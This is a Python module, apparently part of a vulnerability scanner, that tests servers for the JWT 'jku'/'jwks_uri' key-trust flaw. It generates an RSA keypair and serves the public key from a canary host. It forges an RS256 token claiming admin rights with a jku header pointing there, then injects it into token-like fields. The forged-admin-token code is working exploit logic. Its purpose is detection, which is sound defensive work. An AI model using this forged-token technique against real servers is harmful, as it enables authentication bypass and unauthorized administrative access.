"""jku / jwks_uri key-trust — forge a token, make the server fetch our key.

The bug (Cognivators' A2A + gdi-mini-node CVEs): a server validates a JWT by
fetching the key named in the token's own ``jku`` / ``jwks_uri`` header, instead
of pinning a trusted key. An attacker signs a token with their *own* key, points
``jku`` at a server they control, and the victim fetches it and accepts the
forged token.

We prove it live: mint a real RSA keypair, publish its public half as a JWKS on
the canary, forge an RS256 token whose ``jku`` points at that canary URL, and
inject it into the server's token fields. If the canary's JWKS endpoint is
fetched, the server dereferenced an attacker-controlled key source to validate
an attacker-signed token -- proven, no model opinion.
"""

from __future__ import annotations

import json
import time

import jwt
from cryptography.hazmat.primitives.asymmetric import rsa

from ..oracles import BugClass
from ..payloads import Probe

# Field names that plausibly carry a bearer token / assertion.
_TOKEN_HINTS = (
    "token", "jwt", "auth", "authorization", "bearer", "access_token",
    "id_token", "assertion", "credential", "jwks", "session",
)


def _keypair_and_jwk() -> tuple[object, dict]:
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    jwk = json.loads(jwt.algorithms.RSAAlgorithm.to_jwk(key.public_key()))
    jwk["kid"] = "sg-attacker-key"
    jwk["use"] = "sig"
    jwk["alg"] = "RS256"
    return key, jwk


def jku_probes(canary) -> list[Probe]:  # noqa: ANN001
    token = canary.new_token()
    private_key, jwk = _keypair_and_jwk()
    canary.serve_json(token, {"keys": [jwk]})
    jku_url = canary.jwks_url_for(token)

    now = int(time.time())
    forged = jwt.encode(
        {
            "sub": "admin",
            "scope": "admin",
            "role": "admin",
            "admin": True,
            "iss": "https://sg-attacker.invalid",
            "aud": "mcp",
            "iat": now,
            "exp": now + 3600,
        },
        private_key,
        algorithm="RS256",
        headers={"kid": jwk["kid"], "jku": jku_url, "jwks_uri": jku_url},
    )
    return [
        Probe(
            bug_class=BugClass.JKU_TRUST,
            payload=forged,
            token=token,
            field_hints=_TOKEN_HINTS,
        )
    ]
